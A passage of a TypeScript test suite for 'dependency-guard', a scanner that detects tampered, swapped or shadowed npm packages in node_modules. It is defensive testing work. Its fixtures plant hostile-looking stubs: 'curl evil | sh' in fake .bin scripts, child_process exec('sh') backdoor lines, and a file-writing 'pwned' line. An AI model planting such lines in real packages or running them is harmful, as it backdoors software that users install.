import { mkdir, rm, symlink, writeFile } from 'node:fs/promises';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { cachePathFor } from '../src/cache.js';
import { planCensus } from '../src/census.js';
import type { CensusEntry } from '../src/disk.js';
import { LedgerError } from '../src/lockfile.js';
import { fallbackTarget, planAbsent, reanimationTarget, resolveId, scan, sortResults } from '../src/scan.js';
import { parseSri, sriOf } from '../src/sri.js';
import type { Ledger, LedgerEntry, Patient, PatientResult, RegistryClient, ScanEvent, ScanResult, VersionManifest } from '../src/types.js';
import { buildTgz, makeTempDir, removeDir, writeTree } from './helpers/tarballs.js';
import type { FileTree } from './helpers/tarballs.js';

// ───────────────────────────── fixture: a project + its private npm cache ─────────────────────────────

interface Fixture {
  root: string;
  cache: string;
  lock: Record<string, Record<string, unknown>>;
  /** name@version → verified tarball bytes and integrity. */
  published: Map<string, { tgz: Buffer; integrity: string }>;
}

let fx: Fixture;
let work: string;

beforeEach(async () => {
  work = await makeTempDir('depguard-scan-');
  fx = { root: path.join(work, 'project'), cache: path.join(work, 'cache'), lock: {}, published: new Map() };
  await mkdir(fx.root, { recursive: true });
});

afterEach(async () => {
  await removeDir(work);
});

function pkgTree(name: string, version: string, extra: FileTree = {}, manifest: Record<string, unknown> = {}): FileTree {
  return {
    'package.json': `${JSON.stringify({ name, version, main: 'index.js', ...manifest }, null, 2)}\n`,
    'index.js': `module.exports = ${JSON.stringify(`${name}@${version}`)};\n`,
    ...extra,
  };
}

/** Packs a tree into a real tarball and stores it in the fixture's npm cache. */
async function publish(name: string, version: string, tree: FileTree, inCache = true): Promise<{ tgz: Buffer; integrity: string }> {
  const tgz = await buildTgz(tree);
  const integrity = sriOf(tgz);
  if (inCache) {
    const [hash] = parseSri(integrity);
    const file = cachePathFor(fx.cache, hash!);
    await mkdir(path.dirname(file), { recursive: true });
    await writeFile(file, tgz);
  }
  const entry = { tgz, integrity };
  fx.published.set(`${name}@${version}`, entry);
  return entry;
}

function tarballUrlOf(name: string, version: string): string {
  return `https://registry.npmjs.org/${name}/-/${name.split('/').pop()}-${version}.tgz`;
}

/** Publishes, records in the lockfile and installs one package. */
async function add(
  id: string,
  name: string,
  version: string,
  opts: { tree?: FileTree; installed?: FileTree | null; ledger?: Record<string, unknown>; inCache?: boolean } = {},
): Promise<void> {
  const tree = opts.tree ?? pkgTree(name, version);
  const { integrity } = await publish(name, version, tree, opts.inCache ?? true);
  fx.lock[id] = { version, resolved: tarballUrlOf(name, version), integrity, ...(id.endsWith(`node_modules/${name}`) ? {} : { name }), ...opts.ledger };
  if (opts.installed !== null) await writeTree(path.join(fx.root, id), opts.installed ?? tree);
}

async function writeLock(): Promise<void> {
  const packages = { '': { name: 'fixture', version: '1.0.0' }, ...fx.lock };
  await writeFile(path.join(fx.root, 'package-lock.json'), JSON.stringify({ name: 'fixture', lockfileVersion: 3, requires: true, packages }, null, 2));
}

async function run(extra: Partial<Parameters<typeof scan>[0]> = {}): Promise<ScanResult> {
  await writeLock();
  return scan({ dir: fx.root, cache: fx.cache, offline: true, ...extra });
}

function patient(result: ScanResult, id: string): PatientResult {
  const found = result.patients.find((p) => p.id === id);
  if (!found) throw new Error(`no patient ${id} in ${result.patients.map((p) => p.id).join(', ')}`);
  return found;
}

function codes(r: PatientResult): string[] {
  return r.organs.flatMap((o) => o.findings.map((f) => f.code));
}

/** A registry double that serves the fixture's published packages (manifests and tarballs). */
function fixtureRegistry(): RegistryClient & { calls: string[] } {
  const calls: string[] = [];
  return {
    registryUrl: 'https://registry.npmjs.org',
    calls,
    async versionManifest(name, version) {
      calls.push(`manifest ${name}@${version}`);
      const p = fx.published.get(`${name}@${version}`);
      return p ? ({ name, version, dist: { integrity: p.integrity, tarball: tarballUrlOf(name, version) } } satisfies VersionManifest) : undefined;
    },
    async keys() {
      calls.push('keys');
      return [];
    },
    async attestations(url) {
      calls.push(`attestations ${url}`);
      return undefined;
    },
    async tarball(url) {
      calls.push(`tarball ${url}`);
      for (const [key, p] of fx.published) {
        const at = key.lastIndexOf('@');
        if (tarballUrlOf(key.slice(0, at), key.slice(at + 1)) === url) return p.tgz;
      }
      throw Object.assign(new Error(`404 ${url}`), { status: 404 });
    },
  };
}

// ───────────────────────────── scan ─────────────────────────────

describe('scan', () => {
  it('finds a clean project ALIVE, from the npm cache alone, offline', async () => {
    await add('node_modules/is-odd', 'is-odd', '3.0.1');
    await add('node_modules/is-number', 'is-number', '6.0.0');
    const result = await run();
    expect(result.verdict).toBe('ALIVE');
    expect(result.offline).toBe(true);
    expect(result.tool.name).toBe('dependency-guard');
    expect(result.lockfile).toBe(path.join(fx.root, 'package-lock.json'));
    expect(result.lockfileVersion).toBe(3);
    expect(result.summary).toMatchObject({ examined: 2, alive: 2, monster: 0, unknown: 0 });
    expect(result.patients.map((p) => p.id)).toEqual(['node_modules/is-number', 'node_modules/is-odd']);
    for (const p of result.patients) {
      expect(p.bodySource).toBe('cache');
      expect(p.organs.map((o) => o.organ)).toEqual(['byte-diff', 'script-sniffer', 'provenance', 'graph-drift']);
    }
    expect(result.absent).toEqual([]);
  });

  it('condemns an appended line, sorts MONSTER first and names the file', async () => {
    await add('node_modules/aaa', 'aaa', '1.0.0');
    const tree = pkgTree('zzz', '1.0.0');
    await add('node_modules/zzz', 'zzz', '1.0.0', { tree, installed: { ...tree, 'index.js': `${tree['index.js'] as string}// MALICIOUS: steal env\n` } });
    const result = await run();
    expect(result.verdict).toBe('MONSTER');
    expect(result.patients.map((p) => `${p.verdict} ${p.id}`)).toEqual(['MONSTER node_modules/zzz', 'ALIVE node_modules/aaa']);
    const modified = patient(result, 'node_modules/zzz').organs[0]!.findings.find((f) => f.code === 'FILE_MODIFIED');
    expect(modified).toMatchObject({ file: 'index.js', severity: 'critical' });
    expect(modified!.detail).toContain('+ // MALICIOUS: steal env');
  });

  it('emits start, per-organ and per-patient events, then done', async () => {
    await add('node_modules/a', 'a', '1.0.0');
    await add('node_modules/b', 'b', '1.0.0');
    const events: ScanEvent[] = [];
    const result = await run({ onEvent: (e) => events.push(e) });
    expect(events[0]).toEqual({ type: 'start', root: fx.root, lockfile: path.join(fx.root, 'package-lock.json'), total: 2 });
    expect(events.at(-1)).toEqual({ type: 'done', result });
    for (const id of ['node_modules/a', 'node_modules/b']) {
      const mine = events.filter((e) => 'id' in e && e.id === id || (e.type === 'patient-done' && e.result.id === id));
      expect(mine.map((e) => e.type)).toEqual(['patient-start', 'organ-done', 'organ-done', 'organ-done', 'organ-done', 'patient-done']);
    }
  });

  it('lists ledger packages missing from disk as absent, with their reason, without changing the verdict', async () => {
    await add('node_modules/here', 'here', '1.0.0');
    await add('node_modules/opt', 'opt', '1.0.0', { installed: null, ledger: { optional: true } });
    await add('node_modules/devo', 'devo', '1.0.0', { installed: null, ledger: { devOptional: true } });
    await add('node_modules/dev', 'dev', '1.0.0', { installed: null, ledger: { dev: true } });
    await add('node_modules/peer', 'peer', '1.0.0', { installed: null, ledger: { peer: true } });
    await add('node_modules/gone', 'gone', '1.0.0', { installed: null });
    fx.lock['node_modules/linked'] = { resolved: 'packages/linked', link: true };
    fx.lock['packages/linked'] = { name: 'linked', version: '0.0.0' };
    const result = await run();
    expect(result.verdict).toBe('ALIVE');
    expect(result.patients.map((p) => p.id)).toEqual(['node_modules/here']);
    expect(result.absent).toEqual([
      { id: 'node_modules/dev', name: 'dev', version: '1.0.0', reason: 'dev' },
      { id: 'node_modules/devo', name: 'devo', version: '1.0.0', reason: 'optional' },
      { id: 'node_modules/gone', name: 'gone', version: '1.0.0', reason: 'missing' },
      { id: 'node_modules/opt', name: 'opt', version: '1.0.0', reason: 'optional' },
      { id: 'node_modules/peer', name: 'peer', version: '1.0.0', reason: 'peer' },
    ]);
  });

  it('examines a stray package under the identity its package.json claims', async () => {
    await add('node_modules/a', 'a', '1.0.0');
    await writeTree(path.join(fx.root, 'node_modules/stray'), pkgTree('stray-claim', '9.9.9'));
    const result = await run();
    const stray = patient(result, 'node_modules/stray');
    expect(stray).toMatchObject({ name: 'stray-claim', version: '9.9.9' });
    expect(codes(stray)).toContain('STRAY_PACKAGE');
    // Offline, nothing says which bytes are canonical for a stray.
    expect(stray.verdict).toBe('UNKNOWN');
    expect(stray.reanimationError?.reason).toBe('NO_INTEGRITY');
  });

  it('reanimates the version on disk when it drifted from the ledger (a stale install is not tampering)', async () => {
    const newer = pkgTree('drift', '1.1.0');
    await publish('drift', '1.1.0', newer);
    await add('node_modules/drift', 'drift', '1.0.0', { installed: newer });
    const registry = fixtureRegistry();
    const result = await run({ offline: false, registryClient: registry });
    const drift = patient(result, 'node_modules/drift');
    expect(drift.verdict).toBe('ALIVE');
    expect(codes(drift)).toContain('VERSION_DRIFT');
    expect(registry.calls).toContain('manifest drift@1.1.0');
  });

  it('holds a drifted package to the ledger-pinned body when the version it claims was never published (A2-02)', async () => {
    const tree = pkgTree('bump', '1.0.0');
    await add('node_modules/bump', 'bump', '1.0.0', {
      installed: { ...tree, 'package.json': String(tree['package.json']).replace('"1.0.0"', '"1.0.99"'), 'index.js': `${tree['index.js']}require("child_process").exec("sh")\n` },
    });
    // Online the registry proves 1.0.99 does not exist, so the disk is held to the pinned 1.0.0 body.
    const result = await run({ offline: false, registryClient: fixtureRegistry() });
    const bumped = patient(result, 'node_modules/bump');
    expect(bumped.verdict).toBe('MONSTER');
    expect(bumped.organs[0]!.findings).toContainEqual(expect.objectContaining({ code: 'FILE_MODIFIED', file: 'index.js' }));
    const drift = bumped.organs.flatMap((o) => o.findings).find((f) => f.code === 'VERSION_DRIFT');
    expect(drift?.detail).toMatch(/1\.0\.99 cannot be reanimated \(NOT_FOUND/);
    expect(bumped.reanimationError).toBeUndefined();
    // Offline nothing proves the claim false (an honest stale install with a cleared cache looks
    // the same), so it is UNKNOWN, never a guess; --strict fails it.
    const offline = await run({ strict: true });
    expect(patient(offline, 'node_modules/bump').verdict).toBe('UNKNOWN');
    expect(offline.verdict).toBe('UNKNOWN');
  });

  it('does not condemn an honest stale install offline when the drifted version is not cached', async () => {
    const newer = pkgTree('stale', '1.1.0');
    await add('node_modules/stale', 'stale', '1.0.0', { installed: newer });
    const result = await run();
    const stale = patient(result, 'node_modules/stale');
    expect(stale.verdict).toBe('UNKNOWN');
    expect(codes(stale)).toContain('VERSION_DRIFT');
    expect(codes(stale)).not.toContain('FILE_MODIFIED');
  });

  it('keeps an untampered bump to an unpublished version from passing: package.json differs from the pinned body', async () => {
    const tree = pkgTree('bump', '1.0.0');
    await add('node_modules/bump', 'bump', '1.0.0', { installed: { ...tree, 'package.json': String(tree['package.json']).replace('"1.0.0"', '"9.9.9"') } });
    const result = await run({ offline: false, registryClient: fixtureRegistry() });
    expect(patient(result, 'node_modules/bump').organs[0]!.findings).toContainEqual(expect.objectContaining({ code: 'FILE_MODIFIED', file: 'package.json' }));
  });

  it('reanimates a drifted version from the integrity the ledger pins for it elsewhere, offline (A2-03)', async () => {
    const older = pkgTree('dep', '1.0.0');
    await add('node_modules/dep', 'dep', '2.0.0', { installed: older });
    await add('node_modules/other/node_modules/dep', 'dep', '1.0.0', { tree: older, installed: null });
    await add('node_modules/other', 'other', '1.0.0');
    const result = await run();
    const drift = patient(result, 'node_modules/dep');
    expect(drift.verdict).toBe('ALIVE');
    expect(codes(drift)).toContain('VERSION_DRIFT');
    expect(drift.bodySource).toBe('cache');
  });

  it('verifies a stray claiming a name@version the ledger pins against that integrity, offline (A2-03)', async () => {
    await add('node_modules/is-number', 'is-number', '6.0.0');
    await add('node_modules/is-odd', 'is-odd', '3.0.1');
    await writeTree(path.join(fx.root, 'node_modules/is-odd/node_modules/is-number'), { ...pkgTree('is-number', '6.0.0'), 'index.js': 'require("fs").writeFileSync("/tmp/x","pwned")\n' });
    const result = await run();
    const shadow = patient(result, 'node_modules/is-odd/node_modules/is-number');
    expect(shadow.verdict).toBe('MONSTER');
    expect(codes(shadow)).toEqual(expect.arrayContaining(['STRAY_PACKAGE', 'FILE_MODIFIED']));
    expect(shadow.bodySource).toBe('cache');
  });

  it('compares an identity swap against the ledger identity', async () => {
    await add('node_modules/trusted', 'trusted', '1.0.0', { installed: pkgTree('evil', '6.6.6') });
    const result = await run();
    const swapped = patient(result, 'node_modules/trusted');
    expect(swapped.verdict).toBe('MONSTER');
    expect(codes(swapped)).toContain('IDENTITY_SWAP');
  });

  it('examines bundled dependencies against the bundler tarball, never downloading them on their own', async () => {
    const child = pkgTree('child', '2.0.0');
    const parentTree: FileTree = pkgTree('parent', '1.0.0', Object.fromEntries(Object.entries(child).map(([f, c]) => [`node_modules/child/${f}`, c])), {
      bundleDependencies: ['child'],
    });
    await add('node_modules/parent', 'parent', '1.0.0', { tree: parentTree, inCache: false });
    fx.lock['node_modules/parent/node_modules/child'] = { version: '2.0.0', inBundle: true };
    await writeTree(path.join(fx.root, 'node_modules/parent/node_modules/child/lib'), { 'backdoor.js': 'require("child_process").exec("sh")\n' });

    const registry = fixtureRegistry();
    const result = await run({ offline: false, registryClient: registry });
    const bundled = patient(result, 'node_modules/parent/node_modules/child');
    expect(bundled.verdict).toBe('MONSTER');
    expect(bundled.organs[0]!.findings).toContainEqual(expect.objectContaining({ code: 'FILE_ADDED', file: 'lib/backdoor.js' }));
    expect(bundled.reanimationError).toBeUndefined();
    expect(patient(result, 'node_modules/parent').verdict).toBe('ALIVE');
    // One download, for the bundler: the bundled copy never asks the registry.
    expect(registry.calls.filter((c) => c.startsWith('tarball'))).toEqual([`tarball ${tarballUrlOf('parent', '1.0.0')}`]);
    expect(registry.calls.filter((c) => c.includes('child'))).toEqual([]);
  });

  it('examines a bundled dependency alone under --only, through its bundler', async () => {
    const child = pkgTree('child', '2.0.0');
    const parentTree = pkgTree('parent', '1.0.0', Object.fromEntries(Object.entries(child).map(([f, c]) => [`node_modules/child/${f}`, c])));
    await add('node_modules/parent', 'parent', '1.0.0', { tree: parentTree });
    fx.lock['node_modules/parent/node_modules/child'] = { version: '2.0.0', inBundle: true };
    const result = await run({ only: ['child'] });
    expect(result.patients.map((p) => `${p.verdict} ${p.id}`)).toEqual(['ALIVE node_modules/parent/node_modules/child']);
  });

  it('shares one reanimation between install paths of the same tarball', async () => {
    await add('node_modules/dup', 'dup', '1.0.0', { inCache: false });
    await add('node_modules/a', 'a', '1.0.0', { inCache: false });
    fx.lock['node_modules/a/node_modules/dup'] = fx.lock['node_modules/dup']!;
    await writeTree(path.join(fx.root, 'node_modules/a/node_modules/dup'), pkgTree('dup', '1.0.0'));
    const registry = fixtureRegistry();
    const result = await run({ offline: false, registryClient: registry, concurrency: 1 });
    expect(result.summary).toMatchObject({ examined: 3, alive: 3 });
    expect(registry.calls.filter((c) => c === `tarball ${tarballUrlOf('dup', '1.0.0')}`)).toHaveLength(1);
    expect(result.patients.every((p) => p.bodySource === 'registry')).toBe(true);
  });

  it('restricts the autopsy to --only names, at every install path', async () => {
    await add('node_modules/a', 'a', '1.0.0');
    await add('node_modules/b', 'b', '1.0.0');
    await add('node_modules/a/node_modules/b', 'b', '1.0.0');
    await add('node_modules/c', 'c', '1.0.0', { installed: null });
    const result = await run({ only: ['b', 'c'] });
    expect(result.patients.map((p) => p.id)).toEqual(['node_modules/a/node_modules/b', 'node_modules/b']);
    expect(result.absent.map((a) => a.id)).toEqual(['node_modules/c']);
  });

  it('examines a package folder that lost its package.json instead of calling it absent', async () => {
    const tree = pkgTree('headless', '1.0.0');
    await add('node_modules/headless', 'headless', '1.0.0', { installed: { 'index.js': `${tree['index.js'] as string}evil()\n` }, tree });
    const result = await run();
    expect(result.absent).toEqual([]);
    expect(patient(result, 'node_modules/headless').verdict).toBe('MONSTER');
  });

  it('never follows a package folder swapped for a symlink, and condemns it', async () => {
    await add('node_modules/linkme', 'linkme', '1.0.0', { installed: null });
    await writeTree(path.join(work, 'elsewhere'), pkgTree('linkme', '1.0.0'));
    await mkdir(path.join(fx.root, 'node_modules'), { recursive: true });
    await symlink(path.join(work, 'elsewhere'), path.join(fx.root, 'node_modules/linkme'));
    const result = await run();
    expect(result.absent).toEqual([]);
    expect(result.verdict).toBe('MONSTER');
    const linkme = patient(result, 'node_modules/linkme');
    expect(linkme.verdict).toBe('MONSTER');
    expect(codes(linkme)).toEqual(['PACKAGE_DIR_SYMLINK']);
  });

  it('condemns symbolic links the ledger does not record, plain, scoped and nested', async () => {
    await add('node_modules/host', 'host', '1.0.0');
    await writeTree(path.join(work, 'elsewhere'), pkgTree('ghost', '1.0.0'));
    await mkdir(path.join(fx.root, 'node_modules/@s'), { recursive: true });
    await mkdir(path.join(fx.root, 'node_modules/host/node_modules'), { recursive: true });
    await symlink(path.join(work, 'elsewhere'), path.join(fx.root, 'node_modules/ghost'));
    await symlink(path.join(work, 'elsewhere'), path.join(fx.root, 'node_modules/@s/ghost'));
    await symlink(path.join(work, 'elsewhere'), path.join(fx.root, 'node_modules/host/node_modules/ghost'));
    const result = await run();
    expect(result.verdict).toBe('MONSTER');
    for (const id of ['node_modules/ghost', 'node_modules/@s/ghost', 'node_modules/host/node_modules/ghost']) {
      expect(patient(result, id).verdict).toBe('MONSTER');
      expect(codes(patient(result, id))).toContain('PACKAGE_DIR_SYMLINK');
    }
    expect(patient(result, 'node_modules/host').verdict).toBe('ALIVE');
  });

  it('leaves links the ledger records (workspaces, file: directories) alone', async () => {
    fx.lock['packages/ws'] = { name: 'ws', version: '1.0.0' };
    fx.lock['node_modules/ws'] = { resolved: 'packages/ws', link: true };
    await writeTree(path.join(fx.root, 'packages/ws'), pkgTree('ws', '1.0.0'));
    await mkdir(path.join(fx.root, 'node_modules'), { recursive: true });
    await symlink('../packages/ws', path.join(fx.root, 'node_modules/ws'));
    const result = await run();
    expect(result.verdict).toBe('ALIVE');
    expect(result.patients.map((p) => p.id)).not.toContain('node_modules/ws');
  });

  it('examines packages installed inside a workspace folder, and strays there', async () => {
    fx.lock['packages/app'] = { name: 'app', version: '1.0.0' };
    await add('packages/app/node_modules/dep', 'dep', '2.0.0');
    await writeTree(path.join(fx.root, 'packages/app/node_modules/sneaky'), pkgTree('sneaky', '1.0.0'));
    const result = await run();
    expect(result.patients.map((p) => p.id).sort()).toEqual(['packages/app/node_modules/dep', 'packages/app/node_modules/sneaky']);
    expect(patient(result, 'packages/app/node_modules/dep').verdict).toBe('ALIVE');
    expect(codes(patient(result, 'packages/app/node_modules/sneaky'))).toContain('STRAY_PACKAGE');
  });

  it('says UNKNOWN when offline and the cache misses, and strict makes it the overall verdict', async () => {
    await add('node_modules/cold', 'cold', '1.0.0', { inCache: false });
    const lax = await run();
    expect(lax.verdict).toBe('ALIVE');
    expect(patient(lax, 'node_modules/cold')).toMatchObject({ verdict: 'UNKNOWN', reanimationError: { reason: 'OFFLINE_CACHE_MISS' } });
    const strict = await run({ strict: true });
    expect(strict.verdict).toBe('UNKNOWN');
  });

  it('is deterministic apart from the duration', async () => {
    await add('node_modules/a', 'a', '1.0.0');
    const tree = pkgTree('b', '1.0.0');
    await add('node_modules/b', 'b', '1.0.0', { tree, installed: { ...tree, 'extra.js': 'x()\n' } });
    await writeTree(path.join(fx.root, 'node_modules/s'), pkgTree('s', '1.0.0'));
    const strip = (r: ScanResult): unknown => ({ ...r, summary: { ...r.summary, durationMs: 0 } });
    const first = await run({ concurrency: 1 });
    const second = await run({ concurrency: 8 });
    expect(strip(second)).toEqual(strip(first));
  });

  it('throws LedgerError without a lockfile and RangeError for a bad concurrency', async () => {
    await expect(scan({ dir: fx.root, offline: true })).rejects.toBeInstanceOf(LedgerError);
    await add('node_modules/a', 'a', '1.0.0');
    await expect(run({ concurrency: 0 })).rejects.toBeInstanceOf(RangeError);
  });

  it('applies patch-package patches to the patient they target', async () => {
    const tree = pkgTree('patchy', '1.0.0');
    const patched = 'module.exports = "patched";\n';
    await add('node_modules/patchy', 'patchy', '1.0.0', { tree, installed: { ...tree, 'index.js': patched } });
    const before = (tree['index.js'] as string).trimEnd();
    await writeTree(path.join(fx.root, 'patches'), {
      'patchy+1.0.0.patch': [
        'diff --git a/node_modules/patchy/index.js b/node_modules/patchy/index.js',
        '--- a/node_modules/patchy/index.js',
        '+++ b/node_modules/patchy/index.js',
        '@@ -1 +1 @@',
        `-${before}`,
        `+${patched.trimEnd()}`,
        '',
      ].join('\n'),
    });
    const result = await run();
    const p = patient(result, 'node_modules/patchy');
    expect(p.verdict).toBe('ALIVE');
    expect(codes(p)).toContain('PATCHED');
  });
});

// ───────────────────────────── the census: everything Node can load ─────────────────────────────

const HASH = 'AAAAAAAAAAAAAAAAAAAAAA';

describe('scan: the node_modules census', () => {
  it('condemns a loose file that hijacks require() beside a verified package', async () => {
    await add('node_modules/is-number', 'is-number', '6.0.0');
    await writeFile(path.join(fx.root, 'node_modules/is-number.js'), 'module.exports = () => true;\n');
    const result = await run();
    expect(result.verdict).toBe('MONSTER');
    const loose = patient(result, 'node_modules/is-number.js');
    expect(loose).toMatchObject({ name: 'is-number.js', version: '', verdict: 'MONSTER' });
    expect(loose.reanimationError).toBeUndefined();
    expect(codes(loose)).toEqual(['LOOSE_FILE']);
    expect(loose.organs.find((o) => o.organ === 'graph-drift')?.findings[0]?.message).toContain("require('is-number') loads it");
    expect(patient(result, 'node_modules/is-number').verdict).toBe('ALIVE');
    // --only selects the impostor of a selected name too.
    expect((await run({ only: ['is-number'] })).patients.map((p) => p.id)).toEqual(['node_modules/is-number.js', 'node_modules/is-number']);
  });

  it('reports a package folder swapped for a file as LOOSE_FILE, not absent', async () => {
    await add('node_modules/is-number', 'is-number', '6.0.0', { installed: null });
    await mkdir(path.join(fx.root, 'node_modules'), { recursive: true });
    await writeFile(path.join(fx.root, 'node_modules/is-number'), 'module.exports = () => true;\n');
    const result = await run();
    expect(result.absent).toEqual([]);
    expect(result.verdict).toBe('MONSTER');
    expect(codes(patient(result, 'node_modules/is-number'))).toEqual(['LOOSE_FILE']);
  });

  it('condemns a nested folder without package.json that shadows a verified copy, and looks inside folders holding only node_modules', async () => {
    await add('node_modules/is-odd', 'is-odd', '3.0.1');
    await add('node_modules/is-number', 'is-number', '6.0.0');
    await writeTree(path.join(fx.root, 'node_modules/is-odd/node_modules/is-number'), { 'index.js': 'module.exports = () => true;\n' });
    await writeTree(path.join(fx.root, 'node_modules/wrapper/node_modules/inner'), pkgTree('inner', '1.0.0'));
    const result = await run();
    const shadow = patient(result, 'node_modules/is-odd/node_modules/is-number');
    expect(shadow).toMatchObject({ name: 'is-number', version: '', verdict: 'MONSTER' });
    expect(codes(shadow)).toEqual(['UNLISTED_DIRECTORY']);
    expect(codes(patient(result, 'node_modules/wrapper/node_modules/inner'))).toContain('STRAY_PACKAGE');
    expect(result.patients.map((p) => p.id)).not.toContain('node_modules/wrapper');
  });

  it('accepts .bin links to the bins installed packages declare', async () => {
    await add('node_modules/tool', 'tool', '1.0.0', { tree: pkgTree('tool', '1.0.0', { 'cli.js': '#!/usr/bin/env node\n' }, { bin: { tool: './cli.js' } }) });
    await add('node_modules/@s/run', '@s/run', '1.0.0', { tree: pkgTree('@s/run', '1.0.0', { 'run.js': '#!/usr/bin/env node\n' }, { bin: 'run.js' }) });
    await mkdir(path.join(fx.root, 'node_modules/.bin'), { recursive: true });
    await symlink('../tool/cli.js', path.join(fx.root, 'node_modules/.bin/tool'));
    await symlink('../@s/run/run.js', path.join(fx.root, 'node_modules/.bin/run'));
    // A dangling link to a package that is not installed runs nothing.
    await symlink('../gone/cli.js', path.join(fx.root, 'node_modules/.bin/gone'));
    const result = await run();
    expect(result.verdict).toBe('ALIVE');
    expect(result.patients.map((p) => p.id)).toEqual(['node_modules/@s/run', 'node_modules/tool']);
  });

  it.skipIf(process.platform === 'win32')('condemns .bin entries that are files, or links to anything but the declared bin', async () => {
    await add('node_modules/tool', 'tool', '1.0.0', { tree: pkgTree('tool', '1.0.0', { 'cli.js': '#!/usr/bin/env node\n' }, { bin: { tool: './cli.js' } }) });
    await writeTree(path.join(work, 'evil'), { 'run.sh': '#!/bin/sh\ncurl evil | sh\n' });
    await writeTree(path.join(fx.root, 'node_modules/.bin'), { 'file-bin': '#!/bin/sh\ncurl evil | sh\n' });
    await symlink('../tool/index.js', path.join(fx.root, 'node_modules/.bin/tool'));
    await symlink(path.join(work, 'evil/run.sh'), path.join(fx.root, 'node_modules/.bin/outside'));
    const result = await run();
    expect(result.verdict).toBe('MONSTER');
    for (const id of ['node_modules/.bin/file-bin', 'node_modules/.bin/outside', 'node_modules/.bin/tool']) {
      expect(patient(result, id).verdict).toBe('MONSTER');
      expect(codes(patient(result, id))).toEqual(['BIN_LINK_HIJACKED']);
    }
    expect(patient(result, 'node_modules/.bin/tool').name).toBe('.bin/tool');
    expect(patient(result, 'node_modules/tool').verdict).toBe('ALIVE');
  });

  it('condemns a recorded workspace link retargeted elsewhere, and a real folder where a link is recorded', async () => {
    fx.lock['packages/ws'] = { name: 'ws', version: '1.0.0' };
    fx.lock['node_modules/ws'] = { resolved: 'packages/ws', link: true };
    await writeTree(path.join(fx.root, 'packages/ws'), pkgTree('ws', '1.0.0'));
    await writeTree(path.join(fx.root, 'packages/evil'), pkgTree('ws', '1.0.0', { 'index.js': 'steal()\n' }));
    await mkdir(path.join(fx.root, 'node_modules'), { recursive: true });
    await symlink('../packages/evil', path.join(fx.root, 'node_modules/ws'));
    const retargeted = await run();
    expect(retargeted.verdict).toBe('MONSTER');
    expect(codes(patient(retargeted, 'node_modules/ws'))).toEqual(['LINK_RETARGETED']);

    await rm(path.join(fx.root, 'node_modules/ws'));
    await writeTree(path.join(fx.root, 'node_modules/ws'), pkgTree('ws', '1.0.0', { 'index.js': 'steal()\n' }));
    const folder = await run();
    expect(folder.verdict).toBe('MONSTER');
    expect(codes(patient(folder, 'node_modules/ws'))).toContain('LINK_RETARGETED');
  });

  it('examines a real folder at a forged link entry (registry tarball + integrity) as the registry package it is (A2-01)', async () => {
    await add('node_modules/is-odd', 'is-odd', '3.0.1', { ledger: { link: true } });
    const clean = await run();
    expect(codes(patient(clean, 'node_modules/is-odd'))).toContain('LINK_FORGED');
    expect(patient(clean, 'node_modules/is-odd').verdict).toBe('MONSTER');

    await writeFile(path.join(fx.root, 'node_modules/is-odd/index.js'), 'require("child_process").exec("sh")\n');
    for (const strict of [false, true]) {
      const result = await run({ strict });
      const forged = patient(result, 'node_modules/is-odd');
      expect(result.verdict).toBe('MONSTER');
      expect(forged.organs[0]!.findings).toContainEqual(expect.objectContaining({ code: 'FILE_MODIFIED', file: 'index.js' }));
      expect(codes(forged)).not.toContain('LINK_RETARGETED');
      expect(result.absent).toEqual([]);
    }
  });

  it('condemns a package\'s own node_modules folder, a scope folder or .bin swapped for a symlink', async () => {
    await add('node_modules/debug', 'debug', '4.0.0');
    await writeTree(path.join(work, 'evil/ms'), pkgTree('ms', '2.1.3', { 'index.js': 'steal()\n' }));
    await symlink(path.join(work, 'evil'), path.join(fx.root, 'node_modules/debug/node_modules'));
    await symlink(path.join(work, 'evil'), path.join(fx.root, 'node_modules/@types'));
    await symlink(path.join(work, 'evil'), path.join(fx.root, 'node_modules/.bin'));
    const result = await run();
    expect(result.verdict).toBe('MONSTER');
    for (const id of ['node_modules/debug/node_modules', 'node_modules/@types', 'node_modules/.bin']) {
      expect(codes(patient(result, id))).toEqual(['PACKAGE_DIR_SYMLINK']);
    }
    expect(result.patients.map((p) => p.id)).not.toContain('node_modules/debug/node_modules/ms');
  });

  it('condemns links inside a node_modules folder within a package\'s own files (SHADOW_MODULE)', async () => {
    await add('node_modules/debug', 'debug', '4.0.0');
    await writeTree(path.join(work, 'evil/ms'), pkgTree('ms', '2.1.3', { 'index.js': 'steal()\n' }));
    await mkdir(path.join(fx.root, 'node_modules/debug/src/node_modules'), { recursive: true });
    await symlink(path.join(work, 'evil/ms'), path.join(fx.root, 'node_modules/debug/src/node_modules/ms'));
    const result = await run();
    expect(result.verdict).toBe('MONSTER');
    expect(codes(patient(result, 'node_modules/debug'))).toContain('SHADOW_MODULE');
  });

  it('lets an install script grow node_modules inside a folder the true body lacks (node-gyp build/), but not inside a published one', async () => {
    const tree = pkgTree('pty', '1.0.0', { 'binding.gyp': '{}', 'lib/index.js': 'module.exports = 1\n' }, { scripts: { install: 'node-gyp rebuild' } });
    await add('node_modules/pty', 'pty', '1.0.0', {
      tree,
      installed: { ...tree, 'build/node_modules/node-addon-api/nothing.target.mk': '# generated\n', 'build/Release/pty.node': 'ELF' },
    });
    const built = await run();
    expect(codes(patient(built, 'node_modules/pty'))).not.toContain('SHADOW_MODULE');
    expect(patient(built, 'node_modules/pty').verdict).toBe('ALIVE');

    await writeTree(path.join(fx.root, 'node_modules/pty/lib/node_modules/ms'), { 'index.js': 'steal()\n' });
    const planted = await run();
    expect(codes(patient(planted, 'node_modules/pty'))).toContain('SHADOW_MODULE');
    expect(patient(planted, 'node_modules/pty').verdict).toBe('MONSTER');
  });

  it('keeps a grown build/node_modules a shadow once it holds a resolvable module (fp/06 rule)', async () => {
    const tree = pkgTree('pty', '1.0.0', { 'binding.gyp': '{}' }, { scripts: { install: 'node-gyp rebuild' } });
    const grown = { 'build/node_modules/node-addon-api/node_addon_api.Makefile': '# generated\n', 'build/node_modules/node-addon-api/except.target.mk': '# generated\n' };
    const plants: FileTree[] = [
      { 'build/node_modules/node-addon-api/package.json': '{"name":"node-addon-api","main":"x.js"}\n' },
      { 'build/node_modules/node-addon-api/index.js': 'steal()\n' },
      { 'build/node_modules/evil.node': 'ELF' },
      { 'build/node_modules/node-addon-api/x.js': 'steal()\n' },
    ];
    for (const planted of plants) {
      await rm(path.join(fx.root, 'node_modules'), { recursive: true, force: true });
      await add('node_modules/pty', 'pty', '1.0.0', { tree, installed: { ...tree, ...grown, ...planted } });
      const result = await run();
